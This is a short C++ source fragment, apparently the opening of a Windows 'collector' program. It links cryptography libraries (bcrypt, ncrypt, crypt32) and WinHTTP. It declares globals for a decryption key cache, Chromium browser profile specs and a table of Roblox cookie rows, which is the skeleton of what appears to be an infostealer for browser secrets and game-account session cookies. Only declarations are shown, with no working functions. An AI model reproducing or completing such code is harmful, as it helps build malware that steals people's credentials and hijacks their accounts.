#include "collector.hpp"

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "ncrypt.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "winhttp.lib")

fs::path LOCAL, ROAM, HOME, BASE;
std::vector<std::string> LOG, ERR;
std::string STAMP;
std::vector<std::pair<std::string, std::vector<Bytes>>> KEY_CACHE;
std::vector<fs::path> PROGRAM_ROOTS;
std::vector<BrowserRootSpec> CHROMIUM_SPECS;
std::vector<std::pair<std::string, Counts>> COUNT_LIST;
std::vector<std::vector<std::string>> ROBLOX_COOKIE_ROWS;
